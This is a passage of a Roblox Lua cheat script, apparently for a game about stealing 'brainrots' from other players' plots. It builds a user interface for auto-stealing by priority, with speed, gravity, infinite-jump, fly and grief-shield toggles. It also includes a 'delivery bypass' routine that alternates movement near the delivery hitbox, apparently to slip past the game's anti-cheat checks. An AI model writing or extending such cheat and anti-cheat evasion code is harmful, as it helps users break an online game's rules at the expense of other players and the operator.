          Position = UDim2.new(0, 0, 1, -32),
          Size = UDim2.new(1, 0, 0, 32),
          BorderSizePixel = 0,
          Parent = pnl_53,
        })
        bindColor(searchWrap, "BackgroundColor3", "Inset")
        roundCorners(searchWrap, 8)
        addBorder(searchWrap)
        makeUI("TextLabel", {
          Position = UDim2.fromOffset(8, 0),
          Size = UDim2.fromOffset(18, 32),
          BackgroundTransparency = 1,
          Font = CarbonTheme.FontBold,
          Text = "Q",
          TextColor3 = CarbonTheme.SubText,
          TextSize = 11,
          Parent = searchWrap,
        })
        local textBox4 = makeUI("TextBox", {
          Position = UDim2.fromOffset(26, 0),
          Size = UDim2.new(1, -34, 1, 0),
          BackgroundTransparency = 1,
          BorderSizePixel = 0,
          Font = CarbonTheme.Font,
          PlaceholderText = "search brainrots...",
          Text = "",
          TextColor3 = CarbonTheme.Text,
          PlaceholderColor3 = CarbonTheme.SubText,
          TextSize = 12,
          TextXAlignment = Enum.TextXAlignment.Left,
          ClearTextOnFocus = false,
          Parent = searchWrap,
        })
        bindColor(textBox4, "TextColor3", "Text")
        local scr_3 = makeUI("ScrollingFrame", {
          Position = UDim2.new(0, 0, 0, 74),
          Size = UDim2.new(1, 0, 1, -112),
          BackgroundTransparency = 1,
          BorderSizePixel = 0,
          ScrollBarThickness = 3,
          CanvasSize = UDim2.new(0, 0, 0, 0),
          AutomaticCanvasSize = Enum.AutomaticSize.Y,
          Parent = pnl_53,
        })
        bindColor(scr_3, "ScrollBarImageColor3", "Accent2")
        local prioCollapsed = false
        local prioFullSize = nil
        trackConnection2(btn_prio_min.MouseButton1Click:Connect(function()
          prioCollapsed = not prioCollapsed
          if prioCollapsed then
            prioFullSize = pnl_53.Size
            filterBar.Visible = false
            scr_3.Visible = false
            searchWrap.Visible = false
            prioDivider.Visible = false
            animate(pnl_53, 0.18, { Size = UDim2.new(prioFullSize.X.Scale, prioFullSize.X.Offset, 0, 50) })
            btn_prio_min.Text = "+"
          else
            filterBar.Visible = true
            scr_3.Visible = true
            searchWrap.Visible = true
            prioDivider.Visible = true
            animate(pnl_53, 0.18, { Size = prioFullSize or UDim2.new(0, 324, 0, 380) })
            btn_prio_min.Text = "-"
          end
        end))
        addPadding(scr_3, 0, 0, 4, 4)
        makeUI("UIListLayout", {
          Padding = UDim.new(0, 6),
          SortOrder = Enum.SortOrder.LayoutOrder,
          HorizontalAlignment = Enum.HorizontalAlignment.Center,
          Parent = scr_3,
        })
        local v_1334 = userInputService3.TouchEnabled and 28 or 16
        local btn_23 = makeUI("TextButton", {
          AnchorPoint = Vector2.new(1, 1),
          Position = UDim2.new(1, 0, 1, 0),
          Size = UDim2.fromOffset(v_1334, v_1334),
          BackgroundTransparency = 1,
          Text = "",
          ZIndex = 6,
          Parent = pnl_53,
        })
        local pnl_55 = makeUI("Frame", {
          AnchorPoint = Vector2.new(1, 1),
          Position = UDim2.new(1, 0, 1, 0),
          Size = UDim2.new(0, 12, 0, 2),
          BorderSizePixel = 0,
          Parent = btn_23,
        })
        bindColor(pnl_55, "BackgroundColor3", "Accent")
        roundCorners(pnl_55, 1)
        local pnl_56 = makeUI("Frame", {
          AnchorPoint = Vector2.new(1, 1),
          Position = UDim2.new(1, 0, 1, 0),
          Size = UDim2.new(0, 2, 0, 12),
          BorderSizePixel = 0,
          Parent = btn_23,
        })
        bindColor(pnl_56, "BackgroundColor3", "Accent")
        roundCorners(pnl_56, 1)
        local v_1335 = nil
        local position48 = nil
        local absoluteSize8 = nil
        trackConnection2(btn_23.InputBegan:Connect(function(input17)
          if v_1335 then
            return
          end
          if
            input17.UserInputType == Enum.UserInputType.MouseButton1
            or input17.UserInputType == Enum.UserInputType.Touch
          then
            v_1335 = input17
            position48 = input17.Position
            absoluteSize8 = pnl_53.AbsoluteSize
          end
        end))
        trackConnection2(userInputService3.InputEnded:Connect(function(p_699)
          if p_699 ~= v_1335 then
            return
          end
          v_1335 = nil
          if persistState then
            persistState()
          end
        end))
        trackConnection2(userInputService3.InputChanged:Connect(function(input18)
          if not v_1335 then
            return
          end
          local v_1336 = input18 ~= v_1335
          if v_1336 then
            v_1336 = not (
              v_1335.UserInputType == Enum.UserInputType.MouseButton1
              and input18.UserInputType == Enum.UserInputType.MouseMovement
            )
          end
          if v_1336 then
            return
          end
          local scale6 = uiScale.Scale
          if scale6 <= 0 then
            scale6 = 1
          end
          local v_1337 = getViewport()
          local v_1338 = input18.Position - position48
          local v_1339 = math.clamp(
            absoluteSize8.X / scale6 + v_1338.X / scale6,
            300,
            math.max(300, v_1337.X / scale6 - 16)
          )
          local v_1340 = math.clamp(
            absoluteSize8.Y / scale6 + v_1338.Y / scale6,
            220,
            math.max(220, v_1337.Y / scale6 - 8)
          )
          local floor10 = math.floor
          pnl_53.Size = UDim2.fromOffset(math.floor(v_1339), floor10(v_1340))
        end))
        local tbl_187 = {}
        local function fn_495(p_700)
          if str_55 == "" then
            return true
          end
          return tostring(p_700.displayName or ""):lower():find(str_55, 1, true) ~= nil
        end
        local function fn_496(p_701)
          if p_698.filter and not p_698.filter(p_701) then
            return false
          end
          if selectedOwner ~= "All" then
            local ownerName = tostring(actions.getPlotOwner(p_701.plot) or "?")
            if ownerName ~= selectedOwner then
              return false
            end
          end
          return fn_495(p_701)
        end
        local function fn_498(instance27, p_702)
          local worldModel = Instance.new("WorldModel")
          worldModel.Parent = instance27
          local camera14 = Instance.new("Camera")
          camera14.FieldOfView = 55
          camera14.Parent = instance27
          instance27.CurrentCamera = camera14
          task.spawn(function()
            if not running2 or not v_1333 or not instance27.Parent then
              return
            end
            local plots3 = world2:FindFirstChild("Plots")
            local v_1341 = p_702.plot and p_702.plot.Parent and p_702.plot
            local v_1342
            if v_1341 then
              v_1342 = v_1341
            else
              v_1342 = plots3 and p_702.plot and plots3:FindFirstChild(p_702.plot.Name)
            end
            local v_1343 = nil
            if v_1342 then
              local str_56 = tostring(p_702.mutation)
              if str_56 == "nil" or str_56 == "None" or str_56 == "" then
                str_56 = "Default"
              end
              local num_116 = 1e9
              v_1343 = nil
              for _, el_256 in ipairs(v_1342:GetChildren()) do
                if el_256:IsA("Model") and el_256.Name == tostring(p_702.index) then
                  local str_57 = tostring(el_256:GetAttribute("Mutation"))
                  if str_57 == "nil" or str_57 == "None" or str_57 == "" then
                    str_57 = "Default"
                  end
                  local num_117 = 1e9
                  if p_702.position then
                    local getGetPivot4 = function()
                      return el_256:GetPivot().Position
                    end
                    local position49 = p_702.position
                    num_117 = (getGetPivot4() - position49).Magnitude
                  end
                  local v_1344 = (str_57 == str_56 and 0 or 1000000) + num_117
                  if v_1344 < num_116 then
                    v_1343 = el_256
                    num_116 = v_1344
                  end
                end
              end
            end
            v_1343 = v_1343
              or replicatedStorage3.Models.Animals:FindFirstChild(tostring(p_702.index))
            if not v_1343 then
              return
            end
            local v_1345 = v_1343:Clone()
            v_1345.Parent = worldModel
            local function fn_497()
              v_1345:PivotTo(CFrame.new(v_1345:GetPivot().Position) * CFrame.Angles(0, 3.1415926535897931, 0))
            end
            fn_497()
            local rootPart = v_1345.PrimaryPart
              or v_1345:FindFirstChild("HumanoidRootPart")
              or v_1345:FindFirstChildWhichIsA("BasePart")
            for _, part in ipairs(v_1345:GetDescendants()) do
              if part:IsA("BasePart") then
                part.CanCollide = false
                if part == rootPart then
                  part.Anchored = true
                else
                  part.Anchored = false
                end
              end
            end
            local animator = v_1345:FindFirstChildWhichIsA("Animator", true)
            if not animator then
              local animController = v_1345:FindFirstChildOfClass("AnimationController")
                or v_1345:FindFirstChildOfClass("Humanoid")
                or Instance.new("AnimationController", v_1345)
              animator = animController:FindFirstChildOfClass("Animator")
                or Instance.new("Animator", animController)
            end
            local playedAny = false
            local origAnimator = v_1343:FindFirstChildWhichIsA("Animator", true)
            if origAnimator then
              for _, track in ipairs(origAnimator:GetPlayingAnimationTracks()) do
                if track.Animation then
                  pcall(function()
                    local newTrack = animator:LoadAnimation(track.Animation)
                    newTrack:Play()
                    newTrack.TimePosition = track.TimePosition
                    playedAny = true
                  end)
                end
              end
            end
            if not playedAny then
              for _, child in ipairs(v_1345:GetDescendants()) do
                if child:IsA("Animation") and child.AnimationId and child.AnimationId ~= "" then
                  pcall(function()
                    local newTrack = animator:LoadAnimation(child)
                    newTrack:Play()
                    playedAny = true
                  end)
                  if playedAny then
                    break
                  end
                end
              end
            end
            if not playedAny and v_1343 then
              for _, child in ipairs(v_1343:GetDescendants()) do
                if child:IsA("Animation") and child.AnimationId and child.AnimationId ~= "" then
                  pcall(function()
                    local newTrack = animator:LoadAnimation(child)
                    newTrack:Play()
                    playedAny = true
                  end)
                  if playedAny then
                    break
                  end
                end
              end
            end
            local v_1346, v_1347 = v_1345:GetBoundingBox()
            local v_1348 = math.max(v_1347.X, v_1347.Y, v_1347.Z) * 1.8
            local position50 = v_1346.Position
            local position51 = v_1346.Position
            camera14.CFrame = CFrame.new(position50 + Vector3.new( 0, v_1347.Y * 0.2, v_1348),
              position51 + Vector3.new(0, v_1347.Y * 0.05, 0)
            )
          end)
        end
        local function fn_499()
          for _, el_257 in ipairs(tbl_187) do
            local v_1349 = state2.priorityRanks[el_257.key]
            local v_1350 = v_1349 ~= nil
            el_257.stroke.Thickness = v_1350 and 1.8 or 1
            el_257.stroke.Color = v_1350 and CarbonTheme.Accent or CarbonTheme.Stroke
            el_257.stroke.Transparency = 0
            el_257.btn.BackgroundColor3 = v_1350 and CarbonTheme.Sel or CarbonTheme.Inset
            el_257.rank.Visible = v_1350
            el_257.rank.Text = v_1350 and ("#" .. v_1349) or ""
            el_257.rank.TextColor3 = CarbonTheme.Accent
            el_257.btn.LayoutOrder = v_1349 or 256 + el_257.order
            el_257.up.Visible = v_1350
            el_257.down.Visible = v_1350
            el_257.up.TextTransparency = v_1349 == 1 and 0.65 or 0
            el_257.down.TextTransparency = v_1349 == #settings.priorityKeys and 0.65 or 0
          end
        end
        local lastFilterKey = ""
        local function refreshFilterTabs()
          local owners = { "All" }
          local seenOwners = { All = true }
          for _, br in ipairs(state2.brainrots) do
            local ownerName = tostring(actions.getPlotOwner(br.plot) or "?")
            if ownerName ~= "" and ownerName ~= "?" and not seenOwners[ownerName] then
              seenOwners[ownerName] = true
              owners[#owners + 1] = ownerName
            end
          end
          if not seenOwners[selectedOwner] then
            selectedOwner = "All"
          end
          local filterKey = table.concat(owners, "\0") .. "|" .. selectedOwner
          if filterKey == lastFilterKey then
            return
          end
          lastFilterKey = filterKey
          for _, child in ipairs(filterBar:GetChildren()) do
            if child:IsA("TextButton") then
              child:Destroy()
            end
          end
          for idx, ownerName in ipairs(owners) do
            local isSel = ownerName == selectedOwner
            local tabBtn = makeUI("TextButton", {
              Size = UDim2.new(0, math.max(36, #ownerName * 7 + 16), 0, 24),
              BackgroundColor3 = isSel and CarbonTheme.Accent or CarbonTheme.Inset,
              BorderSizePixel = 0,
              Font = isSel and CarbonTheme.FontBold or CarbonTheme.FontMed,
              Text = ownerName,
              TextColor3 = isSel and CarbonTheme.Text or CarbonTheme.SubText,
              TextSize = 11,
              AutoButtonColor = false,
              LayoutOrder = idx,
              Parent = filterBar,
            })
            roundCorners(tabBtn, 7)
            if not isSel then
              addBorder(tabBtn, 1)
            end
            tabBtn.Activated:Connect(function()
              if selectedOwner ~= ownerName then
                selectedOwner = ownerName
                lastFilterKey = ""
                fn_501()
              end
            end)
          end
        end
        local function fn_501()
          if not running2 or not v_1333 or settings.quickHide or not pnl_53.Parent then
            return
          end
          refreshFilterTabs()
          local tbl_188 = {}
          local tbl_189 = {}
          for k_78, el_258 in ipairs(state2.brainrots) do
            local v_1353 = actions._cf217(el_258)
            if fn_496(el_258) then
              local v_1354 = v_1353
                .. "|"
                .. tostring(el_258.index)
                .. "|"
                .. tostring(el_258.mutation)
              tbl_188[v_1354] = el_258
              tbl_189[v_1354] = k_78
            end
          end
          local tbl_190 = {}
          for idx_72 = #tbl_187, 1, -1 do
            local v_1355 = tbl_187[idx_72]
            if tbl_188[v_1355.vpKey] and not tbl_190[v_1355.vpKey] then
              tbl_190[v_1355.vpKey] = v_1355
            else
              v_1355.btn:Destroy()
              table.remove(tbl_187, idx_72)
            end
          end
          for k_79, el_259 in pairs(tbl_188) do
            local v_1356 = tbl_190[k_79]
            if v_1356 then
              local v_1357 = tbl_189[k_79]
              v_1356.br = el_259
              v_1356.order = v_1357
            else
              local v_1358 = actions._cf217(el_259)
              local mutText = tostring(el_259.mutation or "")
              if mutText == "" or mutText == "nil" or mutText == "None" or mutText == "Default" then
                mutText = "Base"
              end
              local traitsList = type(el_259.traits) == "table" and el_259.traits or {}
              local traitsSummary = #traitsList > 0 and table.concat(traitsList, ", ") or tostring(el_259.displayName or "?")
              local pnl_57 = makeUI("Frame", {
                Size = UDim2.new(1, -6, 0, 86),
                BackgroundColor3 = CarbonTheme.Inset,
                BorderSizePixel = 0,
                LayoutOrder = tbl_189[k_79],
                Parent = scr_3,
              })
              bindColor(pnl_57, "BackgroundColor3", "Inset")
              roundCorners(pnl_57, 10)
              local uIStroke3 = makeUI("UIStroke", {
                Thickness = 1,
                Color = CarbonTheme.Stroke,
                ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                Parent = pnl_57,
              })
              local v_1359 = makeUI("TextButton", {
                Size = UDim2.new(1, -34, 1, 0),
                BackgroundTransparency = 1,
                Text = "",
                Parent = pnl_57,
              })
              local thumbBox = makeUI("Frame", {
                Size = UDim2.fromOffset(66, 66),
                Position = UDim2.fromOffset(8, 10),
                BackgroundColor3 = CarbonTheme.Base,
                BorderSizePixel = 0,
                Parent = v_1359,
              })
              bindColor(thumbBox, "BackgroundColor3", "Base")
              roundCorners(thumbBox, 8)
              addBorder(thumbBox, 1)
              fn_498(
                makeUI("ViewportFrame", {
                  Size = UDim2.fromScale(1, 1),
                  BackgroundTransparency = 1,
                  Parent = thumbBox,
                }),
                el_259
              )
              makeUI("TextLabel", {
                Size = UDim2.new(1, -120, 0, 15),
                Position = UDim2.fromOffset(84, 8),
                BackgroundTransparency = 1,
                Font = CarbonTheme.FontMed,
                Text = mutText,
                TextColor3 = mutText == "Base" and CarbonTheme.SubText or CarbonTheme.Accent,
                TextSize = 11,
                TextTruncate = Enum.TextTruncate.AtEnd,
                TextXAlignment = Enum.TextXAlignment.Left,
                Parent = v_1359,
              })
              makeUI("TextLabel", {
                Size = UDim2.new(1, -90, 0, 18),
                Position = UDim2.fromOffset(84, 24),
                BackgroundTransparency = 1,
                Font = CarbonTheme.FontBold,
                Text = tostring(el_259.displayName or "?"),
                TextColor3 = CarbonTheme.Text,
                TextSize = 13,
                TextTruncate = Enum.TextTruncate.AtEnd,
                TextXAlignment = Enum.TextXAlignment.Left,
                Parent = v_1359,
              })
              makeUI("TextLabel", {
                Size = UDim2.new(1, -90, 0, 15),
                Position = UDim2.fromOffset(84, 44),
                BackgroundTransparency = 1,
                Font = CarbonTheme.Font,
                Text = #traitsList > 0 and table.concat(traitsList, ", ") or tostring(actions.getPlotOwner(el_259.plot) or "?"),
                TextColor3 = CarbonTheme.SubText,
                TextSize = 10,
                TextTruncate = Enum.TextTruncate.AtEnd,
                TextXAlignment = Enum.TextXAlignment.Left,
                Parent = v_1359,
              })
              makeUI("TextLabel", {
                Size = UDim2.new(1, -90, 0, 16),
                Position = UDim2.fromOffset(84, 61),
                BackgroundTransparency = 1,
                Font = CarbonTheme.FontBold,
                Text = tostring(el_259.gen or "") .. " - " .. traitsSummary,
                TextColor3 = Color3.fromRGB(74, 222, 128),
                TextSize = 11,
                TextTruncate = Enum.TextTruncate.AtEnd,
                TextXAlignment = Enum.TextXAlignment.Left,
                Parent = v_1359,
              })
              local lbl_14 = makeUI("TextLabel", {
                Size = UDim2.fromOffset(30, 16),
                Position = UDim2.new(1, -34, 0, 6),
                BackgroundTransparency = 1,
                Font = CarbonTheme.FontBold,
                Text = "",
                TextSize = 11,
                TextXAlignment = Enum.TextXAlignment.Right,
                Parent = pnl_57,
              })
              local btn_24 = makeUI("TextButton", {
                Position = UDim2.new(1, -30, 0, 26),
                Size = UDim2.fromOffset(24, 24),
                BackgroundColor3 = CarbonTheme.Raised,
                Text = "▲",
                Font = CarbonTheme.FontBold,
                TextColor3 = CarbonTheme.Text,
                TextSize = 10,
                BorderSizePixel = 0,
                Parent = pnl_57,
              })
              local btn_25 = makeUI("TextButton", {
                Position = UDim2.new(1, -30, 0, 54),
                Size = UDim2.fromOffset(24, 24),
                BackgroundColor3 = CarbonTheme.Raised,
                Text = "▼",
                Font = CarbonTheme.FontBold,
                TextColor3 = CarbonTheme.Text,
                TextSize = 10,
                BorderSizePixel = 0,
                Parent = pnl_57,
              })
              bindColor(btn_24, "BackgroundColor3", "Raised")
              bindColor(btn_25, "BackgroundColor3", "Raised")
              roundCorners(btn_24, 6)
              roundCorners(btn_25, 6)
              local function fn_500(p_703)
                local v_1360 = state2.priorityRanks[v_1358]
                local v_1361 = v_1360 and v_1360 + p_703
                if not v_1361 or v_1361 < 1 or v_1361 > #settings.priorityKeys then
                  return
                end
                local v_1362 = settings.priorityKeys
                local v_1363 = settings.priorityKeys[v_1360]
                settings.priorityKeys[v_1360] = settings.priorityKeys[v_1361]
                v_1362[v_1361] = v_1363
                actions.rebuildPriorityRanks()
                fn_499()
              end
              v_1359.Activated:Connect(function()
                local v_1364 = state2.priorityRanks[v_1358]
                if v_1364 then
                  table.remove(settings.priorityKeys, v_1364)
                elseif #settings.priorityKeys < 256 then
                  settings.priorityKeys[#settings.priorityKeys + 1] = v_1358
                end
                actions.rebuildPriorityRanks()
                fn_499()
              end)
              btn_24.Activated:Connect(function()
                fn_500(-1)
              end)
              btn_25.Activated:Connect(function()
                fn_500(1)
              end)
              tbl_187[#tbl_187 + 1] = {
                btn = pnl_57,
                key = v_1358,
                vpKey = k_79,
                br = el_259,
                order = tbl_189[k_79],
                stroke = uIStroke3,
                rank = lbl_14,
                up = btn_24,
                down = btn_25,
              }
            end
          end
          fn_499()
        end
        local function fn_502(p_704)
          v_1333 = p_704 == true and settings.autoStealPriority == true
          num_115 += 1
          if p_698.onVisible then
            p_698.onVisible(v_1333)
          end
          setVisible(pnl_53, v_1333)
          if v_1333 then
            local v_1365 = num_115
            task.defer(function()
              if v_1365 == num_115 and v_1333 then
                fn_501()
              end
            end)
          else
            for _, el_260 in ipairs(tbl_187) do
              el_260.btn:Destroy()
            end
            tbl_187 = {}
          end
        end
        trackConnection2(textBox4:GetPropertyChangedSignal("Text"):Connect(function()
          str_55 = tostring(textBox4.Text or ""):lower()
          if v_1333 then
            fn_501()
          end
        end))
        trackConnection2(btn_22.Activated:Connect(function()
          if state2.asPrio then
            state2.asPrio:Set(false, true)
          end
          fn_502(false)
        end))
        task.spawn(function()
          while running2 do
            task.wait(0.2)
            if running2 then
              if v_1333 ~= settings.autoStealPriority == true then
                fn_502(settings.autoStealPriority)
              end
              if v_1333 and not settings.quickHide then
                fn_501()
              end
              continue
            end
            break
          end
        end)
        if v_1333 then
          task.defer(fn_501)
        end
        return { setVisible = fn_502, rebuild = fn_501 }
      end
      state2.prioPicker = fn_503({
        title = "Steal Priority",
        pillName = "Priority",
        initVisible = settings.autoStealPriority == true,
        onVisible = function(p_705)
          settings.prioWindow = p_705
          if persistState then
            persistState()
          end
        end,
      })
      state2.setPrioWindow = state2.prioPicker.setVisible
      v_1277:AddSection("Steal Assist")
      state2.autoGiantToggle = v_1277:AddToggle({
        Text = "Auto Giant Potion + Grief Shield",
        Cfg = "AutoGiantPotion",
        Default = settings.autoGiantPotion,
        Callback = function(p_710)
          settings.autoGiantPotion = p_710
        end,
      })
      state2.ragdollTechToggle = v_1277:AddToggle({
        Text = "Auto Ragdoll Tech",
        Cfg = "AutoRagdollTech",
        Default = settings._c0ce5e59534c,
        Callback = function(p_711)
          settings._c0ce5e59534c = p_711
        end,
      })
      getAddToggle(v_1277, "Auto Leave on Steal", "LeaveOnSteal")
      getAddToggle(v_1277, "Auto Kick On 2 Seconds", "AutoLeaveTimer")
      task.spawn(function()
        task.wait()
        task.wait()
        if not running2 then
          return
        end
        v_1278:AddSection("Movement")
        local v_1370 = v_1278:AddWindowToggle({ Text = "Speed" })
        getAddToggle(v_1370, "Enabled", "Speed", nil, nil, true)
        local v_1371 = v_1370:AddWindowToggle({ Text = "More Settings", Key = "Speed / More Settings" })
        v_1370:AddToggle({
          Text = "Delivery Slow",
          Desc = "Slows you down near your DeliveryHitbox while stealing.",
          Cfg = "DeliverySlow",
          Default = settings.deliverySlow,
          Callback = function(enabled)
            settings.deliverySlow = enabled == true
          end,
        })
        v_1370:AddToggle({
          Text = "Delivery Shake",
          Desc = "Shakes left/right near your DeliveryHitbox while stealing.",
          Cfg = "DeliveryShake",
          Default = settings.deliveryShake,
          Callback = function(enabled)
            settings.deliveryShake = enabled == true
          end,
        })
        local fn_504 = function(p_713, p_714, p_715, p_716, p_717, p_718)
          local v_1372 = nil
          v_1371:AddToggle({
            Text = p_713,
            Cfg = p_714,
            Default = settings[v_334.key(p_714)],
            Callback = function(p_719)
              settings[v_334.key(p_714)] = p_719
              if v_1372 then
                v_1372.Instance.Visible = p_719
              end
            end,
          })
          v_1372 = v_1371:AddSlider({
            Text = p_715,
            Min = p_716,
            Max = p_717,
            Cfg = p_718,
            Default = settings[v_334.key(p_718)],
            Decimals = 1,
            Callback = function(p_720)
              settings[v_334.key(p_718)] = p_720
            end,
          })
          if not settings[v_334.key(p_714)] then
            v_1372.Instance.Visible = false
          end
        end
        fn_504("Walk", "WalkOn", "Walk Speed", 0, 80, "SpeedValue")
        fn_504("Stealing", "StealOn", "Steal Speed", 0, 35, "StealingSpeedValue")
        fn_504("Giant", "GiantOn", "Giant Speed", 0, 60, "GiantSpeedValue")
        fn_504("Gravity", "GravityOn", "Gravity", 0, 300, "GravityValue")
        local v_1373 = v_1278:AddWindowToggle({ Text = "Carpet Speed" })
        state2.carpetToggle = v_1373:AddToggle({
          Text = "Enabled",
          Cfg = "CarpetOn",
          ForceBind = true,
          Default = settings.carpetOn,
          Callback = function(p_721)
            actions._cf253(p_721)
          end,
        })
        getAddToggle(v_1373, "Auto Equip", "CarpetAutoEquip")
        v_1373:AddSlider({
          Text = "Carpet Speed",
          Min = 0,
          Max = 500,
          Cfg = "CarpetSpeedValue",
          Default = settings.carpetSpeedValue,
          Decimals = 1,
          Callback = function(p_722)
            settings.carpetSpeedValue = p_722
          end,
        })
        v_1278:AddToggle({
          Text = "Infinite Jump",
          Cfg = "InfJump",
          Default = settings.infJump,
          Callback = function(p_723)
            settings.infJump = p_723
            fn_202(p_723)
          end,
        })
        v_1278:AddDropdown({
          Text = "Fly Tool",
          Cfg = "FlyTool",
          Options = { "Auto", table.unpack(actions._cf238) },
          Default = settings.flyTool,
          Callback = function(p_767)
            settings.flyTool = p_767
          end,
        })
        local autoResetOptions = { "On Ragdoll" }
        for _, cmdName in ipairs(state2.cmdList) do
          autoResetOptions[#autoResetOptions + 1] = cmdName
        end
        local function fn_505()
          local tbl_191 = {}
          if settings.autoResetOnRagdoll then
            settings._987296024612["On Ragdoll"] = true
          end
          for k_80, el_261 in pairs(settings._987296024612) do
            if el_261 then
              tbl_191[#tbl_191 + 1] = k_80
            end
          end
          return tbl_191
        end
        v_1278:AddDropdown({
          Text = "Auto Instant Reset",
          Multi = true,
          Options = autoResetOptions,
          Default = fn_505(),
          Callback = function(p_724)
            settings._987296024612 = {}
            local str_59 = "table"
            if type(p_724) == str_59 then
              for _, el_262 in ipairs(p_724) do
                settings._987296024612[el_262] = true
              end
            end
            settings.autoResetOnRagdoll = settings._987296024612["On Ragdoll"] == true
          end,
        })
        v_1278:AddSection("Combat")

        --// Delivery approach zone velocity alternation
        --// Alternate lateral velocity per rendered frame
        local deliveryBypassHumanoid = nil
        local deliveryBypassOriginalSpeed = nil
        local deliveryBypassWasNear = false
        local deliveryBypassSide = 1
        local deliveryBypassHitbox = nil
        local deliveryBypassMyPlot = nil
        local deliveryBypassCarryKind = nil
        local deliveryBypassLastFind = 0
        local deliveryBypassLastFlip = 0

        local function deliveryBypassRestore()
          state2.deliverySlowActive = false
          if deliveryBypassHumanoid and deliveryBypassHumanoid.Parent and deliveryBypassOriginalSpeed then
            pcall(function()
              deliveryBypassHumanoid.WalkSpeed = deliveryBypassOriginalSpeed
            end)
          end
          deliveryBypassHumanoid = nil
          deliveryBypassOriginalSpeed = nil
          deliveryBypassWasNear = false
          deliveryBypassSide = 1
          deliveryBypassLastFlip = 0
        end

        local function deliveryBypassFindHitbox()
          if os.clock() - deliveryBypassLastFind < 1
            and deliveryBypassHitbox and deliveryBypassHitbox.Parent then
            return deliveryBypassHitbox
          end
          deliveryBypassLastFind = os.clock()
          deliveryBypassHitbox = nil
          deliveryBypassMyPlot = nil

          local plots = world2:FindFirstChild("Plots")
          if not plots then
            return nil
          end

          for _, plot in ipairs(plots:GetChildren()) do
            local sign = plot:FindFirstChild("PlotSign")
            local yourBase = sign and sign:FindFirstChild("YourBase")
            local isMine = yourBase and (
              (yourBase:IsA("BoolValue") and yourBase.Value)
              or (yourBase:IsA("LayerCollector") and yourBase.Enabled)
            )

            if not isMine and sign then
              local surface = sign:FindFirstChild("SurfaceGui")
              local frame = surface and surface:FindFirstChild("Frame")
              local label = frame and frame:FindFirstChild("TextLabel")
            if label then
              local owner = label.Text:gsub("'s [Bb]ase$", ""):gsub("%s+$", "")
              isMine = owner == localPlayer2.Name or owner == localPlayer2.DisplayName
            end
            end

            if isMine then
              deliveryBypassMyPlot = plot
              local hitbox = plot:FindFirstChild("DeliveryHitbox", true)
              if hitbox and hitbox:IsA("BasePart") then
                deliveryBypassHitbox = hitbox
              end
              return deliveryBypassHitbox
            end
          end
          return nil
        end

        local function deliveryBypassIsPointInMyPlot(worldPos)
          if not worldPos then
            return false
          end
          local plotsToCheck = actions._cf207 and actions._cf207() or {}
          if #plotsToCheck == 0 then
            if not deliveryBypassMyPlot or not deliveryBypassMyPlot.Parent then
              deliveryBypassFindHitbox()
            end
            if deliveryBypassMyPlot and deliveryBypassMyPlot.Parent then
              plotsToCheck = { deliveryBypassMyPlot }
            end
          end
          for _, plot in ipairs(plotsToCheck) do
            if plot and plot.Parent then
              local stealHitbox = plot:FindFirstChild("StealHitbox")
              if stealHitbox and stealHitbox:IsA("BasePart") then
                local lp = stealHitbox.CFrame:PointToObjectSpace(worldPos)
                local hs = stealHitbox.Size * 0.5
                if math.abs(lp.X) <= hs.X + 4 and math.abs(lp.Z) <= hs.Z + 4 then
                  return true
                end
              end
              if plot:IsA("Model") then
                local cf, size = plot:GetBoundingBox()
                local lp = cf:PointToObjectSpace(worldPos)
                if math.abs(lp.X) <= size.X * 0.5 and math.abs(lp.Z) <= size.Z * 0.5 then
                  return true
                end
              end
            end
          end
          return false
        end

        local function deliveryBypassGetFrontDir(hitbox)
          if not hitbox then
            return nil
          end
          if not deliveryBypassMyPlot or not deliveryBypassMyPlot.Parent then
            deliveryBypassFindHitbox()
          end
          if deliveryBypassMyPlot and deliveryBypassMyPlot.Parent then
            local stealHitbox = deliveryBypassMyPlot:FindFirstChild("StealHitbox")
            if stealHitbox and stealHitbox:IsA("BasePart") then
              local out = Vector3.new(
                hitbox.Position.X - stealHitbox.Position.X,
                0,
                hitbox.Position.Z - stealHitbox.Position.Z
              )
              if out.Magnitude > 1 then
                return out.Unit
              end
            end
            if deliveryBypassMyPlot:IsA("Model") then
              local cf = deliveryBypassMyPlot:GetBoundingBox()
              local out = Vector3.new(hitbox.Position.X - cf.Position.X, 0, hitbox.Position.Z - cf.Position.Z)
              if out.Magnitude > 1 then
                return out.Unit
              end
            end
          end
          return nil
        end

        local function deliveryBypassStep()
          local useSlow = settings.deliverySlow or settings.deliveryBypass
          local useShake = settings.deliveryShake or settings.deliveryBypass

          if not settings.speed or not (useSlow or useShake) then
            if deliveryBypassWasNear then
              deliveryBypassRestore()
            end
            return
          end

          if not localPlayer2:GetAttribute("Stealing") then
            deliveryBypassCarryKind = nil
            if deliveryBypassWasNear then
              deliveryBypassRestore()
            end
            return
          end

          local character = localPlayer2.Character
          local root = character and character:FindFirstChild("HumanoidRootPart")
          local humanoid = character and character:FindFirstChildOfClass("Humanoid")
          if not root or not humanoid then
            if deliveryBypassWasNear then
              deliveryBypassRestore()
            end
            return
          end

          if deliveryBypassCarryKind == nil then
            deliveryBypassCarryKind = deliveryBypassIsPointInMyPlot(root.Position) and "own" or "steal"
          end
          if deliveryBypassCarryKind == "own" then
            if deliveryBypassWasNear then
              deliveryBypassRestore()
            end
            return
          end

          if deliveryBypassHumanoid ~= humanoid then
            if deliveryBypassWasNear then
              deliveryBypassRestore()
            end
            deliveryBypassHumanoid = humanoid
            deliveryBypassOriginalSpeed = humanoid.WalkSpeed
          end

          local hitbox = deliveryBypassFindHitbox()
          local nearDelivery = false
          local hitboxDist = math.huge
          if hitbox then
            local delta = root.Position - hitbox.Position
            local flatDelta = Vector3.new(delta.X, 0, delta.Z)
            hitboxDist = flatDelta.Magnitude
            local frontDir = deliveryBypassGetFrontDir(hitbox)
            if frontDir then
              local forwardDist = flatDelta:Dot(frontDir)
              if forwardDist > 0 then
                local sideDist = (flatDelta - frontDir * forwardDist).Magnitude
                nearDelivery = ((forwardDist / 38) ^ 2 + (sideDist / 46) ^ 2) <= 1
              else
                nearDelivery = flatDelta.Magnitude <= 46
              end
            else
              nearDelivery = flatDelta.Magnitude <= 46
            end
          end

          if not nearDelivery then
            if deliveryBypassWasNear then
              deliveryBypassRestore()
            end
            return
          end

          if not deliveryBypassWasNear then
            deliveryBypassWasNear = true
            deliveryBypassHumanoid = humanoid
            deliveryBypassOriginalSpeed = humanoid.WalkSpeed
          end

          state2.deliverySlowActive = useSlow

          local baseSpeed
